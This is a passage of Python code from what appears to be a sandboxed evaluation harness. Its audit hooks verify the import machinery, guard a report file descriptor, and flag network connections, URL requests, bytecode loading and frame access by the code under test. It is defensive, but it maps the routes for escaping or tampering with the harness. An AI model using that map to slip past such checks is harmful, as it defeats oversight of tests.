                    if _f_init is None or _f_init.f_code is not _sel_init_code:
                        return
                    _g_sock = None
                    for _k, _v in _dict_items(_sel_dict):
                        if _type(_k) is _str and _k == "socket":
                            _g_sock = _v
                            break
                    if _g_sock is not _sock_mod:
                        return
                    _cur_sp_fn = None
                    for _k, _v in _dict_items(_mod_dict_get(_sock_mod)):
                        if _type(_k) is _str and _k == "socketpair":
                            _cur_sp_fn = _v
                            break
                    if _type(_cur_sp_fn) is not _FunctionType or _func_code_get(_cur_sp_fn) is not _sock_sp_code:
                        return
                    _self = None
                    for _k, _v in _flp_items(_f_pipe.f_locals):
                        if _type(_k) is _str and _k == "self":
                            _self = _v
                            break
                    _init_self = None
                    for _k, _v in _flp_items(_f_init.f_locals):
                        if _type(_k) is _str and _k == "self":
                            _init_self = _v
                            break
                    if _self is None or _init_self is not _self:
                        return
                    _self_cls = _type(_self)
                    _unix_sel_cls = _priv_slot._unix_sel_cls
                    if _self_cls is _base_sel_cls:
                        _inst_dict_desc = _priv_slot._sel_inst_dict_desc
                    elif _unix_sel_cls is not None and _self_cls is _unix_sel_cls:
                        _inst_dict_desc = _priv_slot._unix_inst_dict_desc
                    else:
                        return
                    if _inst_dict_desc is None:
                        return
                    # Verify no class in MRO was mutated with a Python __dict__ descriptor
                    # or a class-level _ssock descriptor shadowing instance __dict__["_ssock"].
                    for _mb in _type_mro_get(_self_cls):
                        if _type(_mb) is not _type:
                            return
                        for _k, _v in _mp_items(_type_dict_get(_mb)):
                            if _type(_k) is _str:
                                if _k == "__dict__" and _type(_v) is not _GetSetDescriptorType:
                                    return
                                if _k == "_ssock":
                                    return
                    _self_dict = _getset_get(_inst_dict_desc, _self, _self_cls)
                    if _type(_self_dict) is not _dict:
                        return
                    for _k, _v in _dict_items(_self_dict):
                        if _type(_k) is _str and _k == "_ssock" and _v is not None:
                            return
                    try:
                        _out.append((True, _sp_fn(_af_unix, _sock_stream, 0)))
                    except _BaseException as _exc:
                        _out.append((False, _exc))
                    return
            except _BaseException:
                return
            finally:
                if _was_gc:
                    _gc_enable()

        _HARNESS_CODE_IDS = _HARNESS_CODE_IDS | frozenset({
            id(_gc_pre.__code__),
            id(_dispatch_hook.__code__),
        })
        _dispatch_hook.__kwdefaults__["_HARNESS_CODE_IDS"] = _HARNESS_CODE_IDS
        _HarnessContext.__exit__.__kwdefaults__["_keepalive"] = _keepalive_refs + (
            _meta_path_keepalive,
            _path_hooks_keepalive,
            _gc_pre.__code__,
            _dispatch_hook.__code__,
        )

        # Hook #2: closure-free, global-free, zero-FunctionType, zero-mutable-state audit hook.
        # Holds ZERO raw C callables (_orig_*), ZERO _nonce_bytes, ZERO _priv_slot, ZERO _getframe,
        # ZERO dict.get/mappingproxy.get, and ZERO list/set/dict/FunctionType in kwdefaults or locals.
        def _audit_hook(
            event,
            args,
            *,
            _report_fd=_report_fd,
            _report_ino=_report_ino,
            _REPORT_FD_PATH_SUFFIX=_REPORT_FD_PATH_SUFFIX,
            _gc_isenabled=_gc_isenabled,
            _gc_disable=_gc_disable,
            _gc_enable=_gc_enable,
            _os_fstat=_raw_os_fstat,
            _os_stat=_raw_os_stat,
            _os_lstat=_raw_os_lstat,
            _os_readlink=_raw_os_readlink,
            _os_getcwd=_raw_os_getcwd,
            _os_write=_raw_os_write,
            _os_exit=_raw_os_exit,
            _sys=_sys,
            _FIE_MOD=_fie_mod,
            _id=id,
            _type=type,
            _FrameType=_types.FrameType,
            _CodeType=_types.CodeType,
            _ModuleType=_types.ModuleType,
            _str=str,
            _bytes=bytes,
            _int=int,
            _bool=bool,
            _list=list,
            _tuple=tuple,
            _dict=dict,
            _len=len,
            _range=range,
            _OSError=OSError,
            _S_IFMT=0o170000,
            _S_IFLNK=0o120000,
            _S_IFREG=0o100000,
            _dict_values=dict.values,
            _dict_items=_dict_items,
            _mp_items=_mp_items,
            _flp_items=_flp_items,
            _type_dict_get=_type_dict_get,
            _type_bases_get=_type_bases_get,
            _mod_dict_get=_mod_dict_get,
            _FF_DICT_GET=_FF_DICT_GET,
            _SFL_DICT_GET=_SFL_DICT_GET,
            _StopIter=StopIteration,
            _PermissionError=PermissionError,
            _BaseException=BaseException,
            _WRITE_FLAGS=WRITE_FLAGS,
            _STRICT_IMPORTS=STRICT_IMPORTS,
            _SELF_CODE_ID=0,
            _HARNESS_CODE_IDS=_HARNESS_CODE_IDS,
            _RUN_POP_EXEC_CODE_ID=_RUN_POP_EXEC_CODE_ID,
            _HARNESS_EXIT_CODE_ID=_HARNESS_EXIT_CODE_ID,
            _TOP_MODULE_CODE_ID=_TOP_MODULE_CODE_ID,
            _CALL_WITH_FRAMES_REMOVED_ID=_CALL_WITH_FRAMES_REMOVED_ID,
            _FIND_AND_LOAD_CODE_ID=_FIND_AND_LOAD_CODE_ID,
            _COMPILE_BYTECODE_CODE_ID=_COMPILE_BYTECODE_CODE_ID,
            _FROZEN_IMPORTLIB_CODE_IDS=_FROZEN_IMPORTLIB_CODE_IDS,
            _FROZEN_IMPORTLIB_EXT_CODE_IDS=_FROZEN_IMPORTLIB_EXT_CODE_IDS,
            _POP_EXEC_CODE_IDS=_POP_EXEC_CODE_IDS,
            _LOADER_METHOD_CODE_IDS=_LOADER_METHOD_CODE_IDS,
            _FROZEN_IMPORTER_CODE_IDS=_FROZEN_IMPORTER_CODE_IDS,
            _SOURCE_FILE_LOADER_CLS=_SOURCE_FILE_LOADER_CLS,
            _FROZEN_IMPORTER_CLS=_FROZEN_IMPORTER_CLS,
            _PINNED_LOADER_SPECS=_PINNED_LOADER_SPECS,
            _ORIG_FIE_IO_ID=_ORIG_FIE_IO_ID,
            _ORIG_FILEIO_ID=_ORIG_FILEIO_ID,
            _ALLOWED_IMPORT_ROOT_PREFIXES=_ALLOWED_IMPORT_ROOT_PREFIXES,
            _ORIG_META_PATH_ID=_ORIG_META_PATH_ID,
            _ORIG_META_PATH_IDS=_ORIG_META_PATH_IDS,
            _ORIG_PATH_HOOKS_ID=_ORIG_PATH_HOOKS_ID,
            _ORIG_PATH_HOOKS_IDS=_ORIG_PATH_HOOKS_IDS,
            _ORIG_PATH_IMPORTER_CACHE_ID=_ORIG_PATH_IMPORTER_CACHE_ID,
            _SEAL_FINDER_ID=_SEAL_FINDER_ID,
            _ORIG_SEAL_CLS_ID=_ORIG_SEAL_CLS_ID,
            _ORIG_SEAL_BASES=_ORIG_SEAL_BASES,
            _ORIG_SEAL_CLS_DICT=_ORIG_SEAL_CLS_DICT,
            _FILE_FINDER_CLS=_FILE_FINDER_CLS,
            _ALLOWED_FF_LOADERS=_ALLOWED_FF_LOADERS,
            _ALLOWED_FF_KEYS=_ALLOWED_FF_KEYS,
            _FIX_CO_STUB_ID=id(_fix_co_filename_stub.__code__),
            _SIGNAL_STUB_ID=id(_signal_stub.__code__),
            _SOCKETPAIR_STUB_ID=id(_socketpair_stub.__code__),
            _OS_DUP_STUB_ID=id(_os_dup_stub.__code__),
            _OS_DUP2_STUB_ID=id(_os_dup2_stub.__code__),
            _OS_CLOSE_STUB_ID=id(_os_close_stub.__code__),
            _OS_CLOSERANGE_STUB_ID=id(_os_closerange_stub.__code__),
            _BLOCKED=BLOCKED,
            _BLOCKED_PREFIXES=BLOCKED_PREFIXES,
            _NATIVE_SEALED_MODS=NATIVE_SEALED_MODS,
            _NATIVE_SEALED_PATH_TOKENS=NATIVE_SEALED_PATH_TOKENS,
            _BLOCKED_IMPORT_EXACT=BLOCKED_IMPORT_EXACT,
            _BLOCKED_IMPORT_ROOTS=BLOCKED_IMPORT_ROOTS,
            _STRICT_IMPORT_EXTRA=STRICT_IMPORT_EXTRA,
            _ALLOWED_SUBPROCESS_IMPORTERS=ALLOWED_SUBPROCESS_IMPORTERS,
            _PSYCOPG_PQ_MISC_REALS=PSYCOPG_PQ_MISC_REALS,
            _PSYCOPG_PQ_INIT_REALS=PSYCOPG_PQ_INIT_REALS,
            _PROTECTED_IMPORTER_REALS=PROTECTED_IMPORTER_REALS,
            _PROTECTED_FILENAME_SUFFIXES=PROTECTED_FILENAME_SUFFIXES,
            _STDLIB_SUBPROCESS_REAL=STDLIB_SUBPROCESS_REAL,
            _STDLIB_IMPORTLIB_INIT_REAL=STDLIB_IMPORTLIB_INIT_REAL,
            _STDLIB_IMPORTLIB_UTIL_REAL=STDLIB_IMPORTLIB_UTIL_REAL,
            _STDLIB_CONCURRENT_FUTURES_INIT_REAL=STDLIB_CONCURRENT_FUTURES_INIT_REAL,
            _STDLIB_TYPES_REAL=STDLIB_TYPES_REAL,
            _STDLIB_ASYNCIO_TASKS_REAL=STDLIB_ASYNCIO_TASKS_REAL,
        ):
            _was_gc = _gc_isenabled()
            if _was_gc:
                _gc_disable()
            hit = None
            try:
                if _type(event) is not _str or _type(args) is not _tuple:
                    hit = "audit.non_str_event"
                else:
                    # Inlined import-machinery integrity verification (zero dict.get/mappingproxy.get).
                    _machinery_ok = True
                    if event in (
                        "import",
                        "marshal.loads",
                        "compile",
                        "_harness.socketpair.register",
                        "_harness.stdlib.register",
                        "_harness.imp.fix_co_filename",
                    ):
                        _mp = _ph = _pic = None
                        for _k, _v in _dict_items(_mod_dict_get(_sys)):
                            if _type(_k) is _str:
                                if _k == "meta_path":
                                    _mp = _v
                                elif _k == "path_hooks":
                                    _ph = _v
                                elif _k == "path_importer_cache":
                                    _pic = _v
                        if _type(_mp) is not _list or _id(_mp) != _ORIG_META_PATH_ID or _len(_mp) != _len(_ORIG_META_PATH_IDS):
                            _machinery_ok = False
                        if _machinery_ok:
                            for _i in _range(_len(_ORIG_META_PATH_IDS)):
                                if _id(_mp[_i]) != _ORIG_META_PATH_IDS[_i]:
                                    _machinery_ok = False
                                    break
                        if _machinery_ok and _id(_mp[0]) != _SEAL_FINDER_ID:
                            _machinery_ok = False
                        if _machinery_ok:
                            _seal_cls = _type(_mp[0])
                            if _id(_seal_cls) != _ORIG_SEAL_CLS_ID or _type(_seal_cls) is not _type:
                                _machinery_ok = False
                            else:
                                _cur_sb = _type_bases_get(_seal_cls)
                                if _len(_cur_sb) != _len(_ORIG_SEAL_BASES):
                                    _machinery_ok = False
                                else:
                                    for _bi in _range(_len(_ORIG_SEAL_BASES)):
                                        if _cur_sb[_bi] is not _ORIG_SEAL_BASES[_bi]:
                                            _machinery_ok = False
                                            break
                                if _machinery_ok:
                                    _cls_dict = _type_dict_get(_seal_cls)
                                    if _len(_cls_dict) != _len(_ORIG_SEAL_CLS_DICT):
                                        _machinery_ok = False
                                    else:
                                        _matched = 0
                                        for _k, _v in _mp_items(_cls_dict):
                                            if _type(_k) is not _str:
                                                _machinery_ok = False
                                                break
                                            _found = False
                                            for _ck, _cid in _ORIG_SEAL_CLS_DICT:
                                                if _k == _ck:
                                                    if _id(_v) != _cid:
                                                        _machinery_ok = False
                                                    _found = True
                                                    _matched += 1
                                                    break
                                            if not _found or not _machinery_ok:
                                                _machinery_ok = False
                                                break
                                        if _matched != _len(_ORIG_SEAL_CLS_DICT):
                                            _machinery_ok = False
                        if _machinery_ok:
                            if _type(_ph) is not _list or _id(_ph) != _ORIG_PATH_HOOKS_ID or _len(_ph) != _len(_ORIG_PATH_HOOKS_IDS):
                                _machinery_ok = False
                            else:
                                for _i in _range(_len(_ORIG_PATH_HOOKS_IDS)):
                                    if _id(_ph[_i]) != _ORIG_PATH_HOOKS_IDS[_i]:
                                        _machinery_ok = False
                                        break
                        if _machinery_ok:
                            if _type(_pic) is not _dict or _id(_pic) != _ORIG_PATH_IMPORTER_CACHE_ID:
                                _machinery_ok = False
                            else:
                                for _v in _dict_values(_pic):
                                    if _v is None:
                                        continue
                                    if _type(_v) is not _FILE_FINDER_CLS:
                                        _machinery_ok = False
                                        break
                                    _vd = _FF_DICT_GET(_v)
                                    if _type(_vd) is not _dict:
                                        _machinery_ok = False
                                        break
                                    _loaders = None
                                    for _vk, _vv in _dict_items(_vd):
                                        if _type(_vk) is not _str or _vk not in _ALLOWED_FF_KEYS:
                                            _machinery_ok = False
                                            break
                                        if _vk == "_loaders":
                                            _loaders = _vv
                                    if not _machinery_ok or _type(_loaders) is not _list:
                                        _machinery_ok = False
                                        break
                                    for _pair in _loaders:
                                        if _type(_pair) is not _tuple or _len(_pair) != 2 or _type(_pair[0]) is not _str:
                                            _machinery_ok = False
                                            break
                                        _lcls = _pair[1]
                                        _ok_l = False
                                        for _al in _ALLOWED_FF_LOADERS:
                                            if _lcls is _al:
                                                _ok_l = True
                                                break
                                        if not _ok_l:
                                            _machinery_ok = False
                                            break
                                    if not _machinery_ok:
                                        break
                        _mp = _ph = _pic = _vd = _loaders = None

                    # Inlined importlib loader-stack verification when needed (zero dict.get/mappingproxy.get).
                    _need_loader_check = False
                    _loader_imm = None
                    _loader_exp_path = None
                    if event in ("marshal.loads", "compile"):
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _loader_imm = _e.__traceback__.tb_frame.f_back
                            _e = None
                        _need_loader_check = True
                    elif event == "_harness.imp.fix_co_filename":
                        if _len(args) == 3 and _type(args[0]) is _CodeType and _type(args[1]) is _str and args[1] and _type(args[2]) is _list and _len(args[2]) == 1:
                            try:
                                raise _StopIter
                            except _StopIter as _e:
                                _f0 = _e.__traceback__.tb_frame.f_back
                                _e = None
                            if _f0 is not None and _id(_f0.f_code) == _FIX_CO_STUB_ID and _f0.f_back is not None and _id(_f0.f_back.f_code) == _COMPILE_BYTECODE_CODE_ID:
                                _loader_imm = _f0.f_back
                                _loader_exp_path = args[1]
                                _need_loader_check = True
                    elif event == "import" and args and _type(args[0]) is _str and args[0] == "subprocess":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f0 = _e.__traceback__.tb_frame.f_back
                            _e = None
                        _cf0 = None
                        while _f0 is not None:
                            if _id(_f0.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS:
                                _cf0 = _f0
                                break
                            _f0 = _f0.f_back
                        if _cf0 is not None and _type(_cf0.f_code.co_name) is _str and _cf0.f_code.co_name == "<module>" and _cf0.f_back is not None:
                            _loader_imm = _cf0.f_back
                            _loader_exp_path = _cf0.f_code.co_filename
                            _need_loader_check = True

                    _loader_ok = False
                    if _need_loader_check and _machinery_ok:
                        _loader_ok = True
                        _imm = _loader_imm
                        while _imm is not None and _id(_imm.f_code) == _CALL_WITH_FRAMES_REMOVED_ID:
                            _imm = _imm.f_back
                        if _imm is None or _id(_imm.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS:
                            _loader_ok = False
                        if _loader_ok:
                            _imm_back = _imm.f_back
                            if _imm_back is None or (
                                _id(_imm_back.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS
                                and _id(_imm_back.f_code) not in _HARNESS_CODE_IDS
                            ):
                                _loader_ok = False
                        if _loader_ok:
                            _fie_io = None
                            for _k, _v in _dict_items(_mod_dict_get(_FIE_MOD)):
                                if _type(_k) is _str and _k == "_io":
                                    _fie_io = _v
                                    break
                            _fie_fileio = None
                            if _type(_fie_io) is _ModuleType and _id(_fie_io) == _ORIG_FIE_IO_ID:
                                for _k, _v in _dict_items(_mod_dict_get(_fie_io)):
                                    if _type(_k) is _str and _k == "FileIO":
                                        _fie_fileio = _v
                                        break
                            if _id(_fie_fileio) != _ORIG_FILEIO_ID:
                                _loader_ok = False
                        if _loader_ok:
                            for _lcls, _lbases, _litems in _PINNED_LOADER_SPECS:
                                _cb = _type_bases_get(_lcls)
                                if _len(_cb) != _len(_lbases):
                                    _loader_ok = False
                                    break
                                for _bi in _range(_len(_lbases)):
                                    if _cb[_bi] is not _lbases[_bi]:
                                        _loader_ok = False
                                        break
                                if not _loader_ok:
                                    break
                                _ld = _type_dict_get(_lcls)
                                if _len(_ld) != _len(_litems):
                                    _loader_ok = False
                                    break
                                _lmatched = 0
                                for _k, _v in _mp_items(_ld):
                                    if _type(_k) is not _str:
                                        _loader_ok = False
                                        break
                                    _lfound = False
                                    for _lk, _lcid in _litems:
                                        if _k == _lk:
                                            if _id(_v) != _lcid:
                                                _loader_ok = False
                                            _lfound = True
                                            _lmatched += 1
                                            break
                                    if not _lfound or not _loader_ok:
                                        _loader_ok = False
                                        break
                                if not _loader_ok or _lmatched != _len(_litems):
                                    _loader_ok = False
                                    break
                        _exp_real = None
                        if _loader_ok and _loader_exp_path is not None:
                            if _type(_loader_exp_path) is not _str or not _loader_exp_path:
                                _loader_ok = False
                            else:
                                _rp_p = _loader_exp_path if _loader_exp_path.startswith("/") else (_os_getcwd() + "/" + _loader_exp_path)
                                _rp_q = _tuple(_rp_p.split("/"))
                                _rp_acc = ()
                                _rp_hops = 0
                                while _rp_q:
                                    _rp_c = _rp_q[0]
                                    _rp_q = _rp_q[1:]
                                    if not _rp_c or _rp_c == ".":
                                        continue
                                    if _rp_c == "..":
                                        if _rp_acc:
                                            _rp_acc = _rp_acc[:-1]
                                        continue
                                    _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                                    try:
                                        _rp_st = _os_lstat(_rp_cand)
                                    except _OSError:
                                        _rp_acc = _rp_acc + (_rp_c,)
                                        continue
                                    if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                                        _rp_hops += 1
                                        if _rp_hops > 64:
                                            _rp_acc = _rp_acc + (_rp_c,)
                                            continue
                                        try:
                                            _rp_lnk = _os_readlink(_rp_cand)
                                        except _OSError:
                                            _rp_acc = _rp_acc + (_rp_c,)
                                            continue
                                        if _rp_lnk.startswith("/"):
                                            _rp_acc = ()
                                        _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                                        continue
                                    _rp_acc = _rp_acc + (_rp_c,)
                                _exp_real = "/" + "/".join(_rp_acc)
                        if _loader_ok:
                            _has_find_and_load = False
                            _saw_loader_match = False
                            _cur = _imm
                            while _cur is not None:
                                _fcid = _id(_cur.f_code)
                                if _fcid in _LOADER_METHOD_CODE_IDS:
                                    _ldr = None
                                    for _k, _v in _flp_items(_cur.f_locals):
                                        if _type(_k) is _str and _k == "self":
                                            _ldr = _v
                                            break
                                    if _ldr is None or _type(_ldr) is not _SOURCE_FILE_LOADER_CLS:
                                        _loader_ok = False
                                        break
                                    _ldr_dict = _SFL_DICT_GET(_ldr)
                                    if _type(_ldr_dict) is not _dict:
                                        _ldr_dict = None
                                        _loader_ok = False
                                        break
                                    _ldr_path = None
                                    for _dk, _dv in _dict_items(_ldr_dict):
                                        if _type(_dk) is not _str or (_dk != "name" and _dk != "path"):
                                            _loader_ok = False
                                            break
                                        if _dk == "path":
                                            _ldr_path = _dv
                                    _ldr_dict = None
                                    if not _loader_ok or _type(_ldr_path) is not _str or not _ldr_path:
                                        _loader_ok = False
                                        break
                                    try:
                                        _st = _os_stat(_ldr_path)
                                    except _OSError:
                                        _loader_ok = False
                                        break
                                    if (_st.st_mode & _S_IFMT) != _S_IFREG:
                                        _loader_ok = False
                                        break
                                    _rp_p = _ldr_path if _ldr_path.startswith("/") else (_os_getcwd() + "/" + _ldr_path)
                                    _rp_q = _tuple(_rp_p.split("/"))
                                    _rp_acc = ()
                                    _rp_hops = 0
                                    while _rp_q:
                                        _rp_c = _rp_q[0]
                                        _rp_q = _rp_q[1:]
                                        if not _rp_c or _rp_c == ".":
                                            continue
                                        if _rp_c == "..":
                                            if _rp_acc:
                                                _rp_acc = _rp_acc[:-1]
                                            continue
                                        _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                                        try:
                                            _rp_st = _os_lstat(_rp_cand)
                                        except _OSError:
                                            _rp_acc = _rp_acc + (_rp_c,)
                                            continue
                                        if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                                            _rp_hops += 1
                                            if _rp_hops > 64:
                                                _rp_acc = _rp_acc + (_rp_c,)
                                                continue
                                            try:
                                                _rp_lnk = _os_readlink(_rp_cand)
                                            except _OSError:
                                                _rp_acc = _rp_acc + (_rp_c,)
                                                continue
                                            if _rp_lnk.startswith("/"):
                                                _rp_acc = ()
                                            _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                                            continue
                                        _rp_acc = _rp_acc + (_rp_c,)
                                    _ldr_real = "/" + "/".join(_rp_acc)
                                    if not _ldr_real.startswith(_ALLOWED_IMPORT_ROOT_PREFIXES):
                                        _loader_ok = False
                                        break
                                    if not _saw_loader_match:
                                        if _exp_real is not None and _ldr_real != _exp_real:
                                            _loader_ok = False
                                            break
                                        _saw_loader_match = True
                                elif _fcid in _FROZEN_IMPORTER_CODE_IDS:
                                    _fcls = None
                                    for _k, _v in _flp_items(_cur.f_locals):
                                        if _type(_k) is _str and _k == "cls":
                                            _fcls = _v
                                            break
                                    if _fcls is not None and _fcls is not _FROZEN_IMPORTER_CLS:
                                        _loader_ok = False
                                        break
                                if _fcid == _FIND_AND_LOAD_CODE_ID:
                                    _has_find_and_load = True
                                    break
                                _cur = _cur.f_back
                            if not _has_find_and_load or (_exp_real is not None and not _saw_loader_match):
                                _loader_ok = False

                    if event == "_harness.exit.record_exc":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _len(args) == 1
                            and _type(args[0]) is _bytes
                            and _f is not None
                            and _id(_f.f_code) == _HARNESS_EXIT_CODE_ID
                            and _f.f_back is not None
                            and _id(_f.f_back.f_code) == _TOP_MODULE_CODE_ID
                            and _f.f_back.f_back is None
                        ):
                            hit = "_harness.exit.record_exc:blocked"
                    elif event == "_harness.exit.finish":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _len(args) == 0
                            and _f is not None
                            and _id(_f.f_code) == _HARNESS_EXIT_CODE_ID
                            and _f.f_back is not None
                            and _id(_f.f_back.f_code) == _TOP_MODULE_CODE_ID
                            and _f.f_back.f_back is None
                        ):
                            hit = "_harness.exit.finish:blocked"
                    elif event == "_harness.socketpair.register":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _machinery_ok
                            and _len(args) == 0
                            and _f is not None
                            and _id(_f.f_code) == _RUN_POP_EXEC_CODE_ID
                        ):
                            hit = "_harness.socketpair.register:blocked"
                    elif event == "_harness.stdlib.register":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _machinery_ok
                            and _len(args) == 1
                            and _type(args[0]) is _str
                            and args[0] in (
                                "socket",
                                "asyncio.runners",
                                "asyncio.events",
                                "asyncio.base_events",
                                "asyncio.selector_events",
                                "asyncio.unix_events",
                            )
                            and _f is not None
                            and _id(_f.f_code) == _RUN_POP_EXEC_CODE_ID
                        ):
                            hit = "_harness.stdlib.register:blocked"
                    elif event == "_harness.os.dup":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _len(args) == 2
                            and _type(args[0]) is _int
                            and args[0] != _report_fd
                            and _type(args[1]) is _list
                            and _len(args[1]) == 1
                            and _f is not None
                            and _id(_f.f_code) == _OS_DUP_STUB_ID
                        ):
                            _fd_lbl = args[0] if (_len(args) > 0 and _type(args[0]) is _int) else "<non-int>"
                            hit = f"os.dup.report_fd:{_fd_lbl}"
                    elif event == "_harness.os.dup2":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _len(args) == 4
                            and _type(args[0]) is _int
                            and _type(args[1]) is _int
                            and (_type(args[2]) is _bool or _type(args[2]) is _int)
                            and args[0] != _report_fd
                            and args[1] != _report_fd
                            and _type(args[3]) is _list
                            and _len(args[3]) == 1
                            and _f is not None
                            and _id(_f.f_code) == _OS_DUP2_STUB_ID
                        ):
                            hit = "os.dup2.report_fd:blocked"
                    elif event == "_harness.os.close":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _len(args) == 2
                            and _type(args[0]) is _int
                            and args[0] != _report_fd
                            and _type(args[1]) is _list
                            and _len(args[1]) == 1
                            and _f is not None
                            and _id(_f.f_code) == _OS_CLOSE_STUB_ID
                        ):
                            _fd_lbl = args[0] if (_len(args) > 0 and _type(args[0]) is _int) else "<non-int>"
                            hit = f"os.close.report_fd:{_fd_lbl}"
                    elif event == "_harness.os.closerange":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if not (
                            _len(args) == 3
                            and _type(args[0]) is _int
                            and _type(args[1]) is _int
                            and not (args[0] <= _report_fd < args[1])
                            and _type(args[2]) is _list
                            and _len(args[2]) == 1
                            and _f is not None
                            and _id(_f.f_code) == _OS_CLOSERANGE_STUB_ID
                        ):
                            hit = "os.closerange.report_fd:blocked"
                    elif event == "_harness.imp.fix_co_filename":
                        if not _loader_ok:
                            _p = args[1] if _len(args) > 1 else ""
                            hit = f"_imp._fix_co_filename:{_p if _type(_p) is _str else '<path>'}"
                    elif event == "_harness.signal.call":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        # _signal_stub always passes a fresh empty list; len == 1 holds iff _dispatch_hook
                        # validated the pinned write-once Runner identity and approved the call.
                        if not (
                            _len(args) == 3
                            and _type(args[2]) is _list
                            and _len(args[2]) == 1
                            and _f is not None
                            and _id(_f.f_code) == _SIGNAL_STUB_ID
                        ):
                            hit = "signal.signal:blocked"
                    elif event == "_harness.socketpair.call":
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        # _socketpair_stub always passes a fresh empty list; len == 1 holds iff _dispatch_hook
                        # validated the pinned write-once BaseSelectorEventLoop/_UnixSelectorEventLoop identity.
                        if not (
                            _len(args) == 3
                            and _type(args[2]) is _list
                            and _len(args[2]) == 1
                            and _f is not None
                            and _id(_f.f_code) == _SOCKETPAIR_STUB_ID
                        ):
                            hit = "socket.socketpair:blocked"
                    elif event in ("socket.connect", "socket.sendto", "http.client.connect"):
                        raw = args[1] if _len(args) > 1 else ""
                        if _type(raw) is _tuple and raw:
                            first = raw[0]
                            host = first if _type(first) is _str else (
                                first.decode("utf-8", "replace") if _type(first) is _bytes else "<addr>"
                            )
                        elif _type(raw) is _str:
                            host = raw
                        elif _type(raw) is _bytes:
                            host = raw.decode("utf-8", "replace")
                        else:
                            host = "<addr>"
                        hit = f"{event}:{host}"
                    elif event == "urllib.Request":
                        first = args[0] if args else ""
                        url = first if _type(first) is _str else "<url>"
                        hit = f"urllib.Request:{url}"
                    elif event == "sys._getframe":
                        target_frame = args[0] if args else None
                        if target_frame is not None and _type(target_frame) is _FrameType:
                            tc_id = _id(target_frame.f_code)
                            if tc_id == _SELF_CODE_ID or tc_id in _HARNESS_CODE_IDS:
                                hit = "sys._getframe.harness_frame"
                            elif _type(target_frame.f_code.co_filename) is _str and target_frame.f_code.co_filename == "<audit-snippet>":
                                try:
                                    raise _StopIter
                                except _StopIter as _e:
                                    imm = _e.__traceback__.tb_frame.f_back
                                    _e = None
                                if imm is not None and _type(imm.f_code.co_filename) is _str and imm.f_code.co_filename == "<audit-snippet>":
                                    hit = "sys._getframe.snippet_direct"
                    elif event == "marshal.loads":
                        if not _loader_ok:
                            hit = "marshal.loads:blocked"
                    elif event == "code.__new__":
                        raw_fn = args[1] if _len(args) > 1 else ""
                        raw_name = args[2] if _len(args) > 2 else ""
                        fn_str = raw_fn if _type(raw_fn) is _str else ""
                        nm_str = raw_name if _type(raw_name) is _str else ""
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            imm = _e.__traceback__.tb_frame.f_back
                            _e = None
                        imm_raw_fn = imm.f_code.co_filename if (imm is not None and _type(imm.f_code.co_filename) is _str) else ""
                        imm_nm = imm.f_code.co_name if (imm is not None and _type(imm.f_code.co_name) is _str) else ""
                        _rp_res = ()
                        for _rp_in in (imm_raw_fn, fn_str):
                            if _type(_rp_in) is not _str or not _rp_in:
                                _rp_res = _rp_res + ("",)
                                continue
                            _rp_p = _rp_in if _rp_in.startswith("/") else (_os_getcwd() + "/" + _rp_in)
                            _rp_q = _tuple(_rp_p.split("/"))
                            _rp_acc = ()
                            _rp_hops = 0
                            while _rp_q:
                                _rp_c = _rp_q[0]
                                _rp_q = _rp_q[1:]
                                if not _rp_c or _rp_c == ".":
                                    continue
                                if _rp_c == "..":
                                    if _rp_acc:
                                        _rp_acc = _rp_acc[:-1]
                                    continue
                                _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                                try:
                                    _rp_st = _os_lstat(_rp_cand)
                                except _OSError:
                                    _rp_acc = _rp_acc + (_rp_c,)
                                    continue
                                if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                                    _rp_hops += 1
                                    if _rp_hops > 64:
                                        _rp_acc = _rp_acc + (_rp_c,)
                                        continue
                                    try:
                                        _rp_lnk = _os_readlink(_rp_cand)
                                    except _OSError:
                                        _rp_acc = _rp_acc + (_rp_c,)
                                        continue
                                    if _rp_lnk.startswith("/"):
                                        _rp_acc = ()
                                    _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                                    continue
                                _rp_acc = _rp_acc + (_rp_c,)
                            _rp_res = _rp_res + ("/" + "/".join(_rp_acc),)
                        if not (
                            _rp_res[0] == _STDLIB_TYPES_REAL
                            and imm_nm == "coroutine"
                            and nm_str == "__sleep0"
                            and fn_str
                            and _rp_res[1] == _STDLIB_ASYNCIO_TASKS_REAL
                        ):
                            hit = "code.__new__:blocked"
                    elif event == "compile":
                        raw_fn = args[1] if _len(args) > 1 else ""
                        if _type(raw_fn) is _bytes:
                            fn_str = raw_fn.decode("utf-8", "replace")
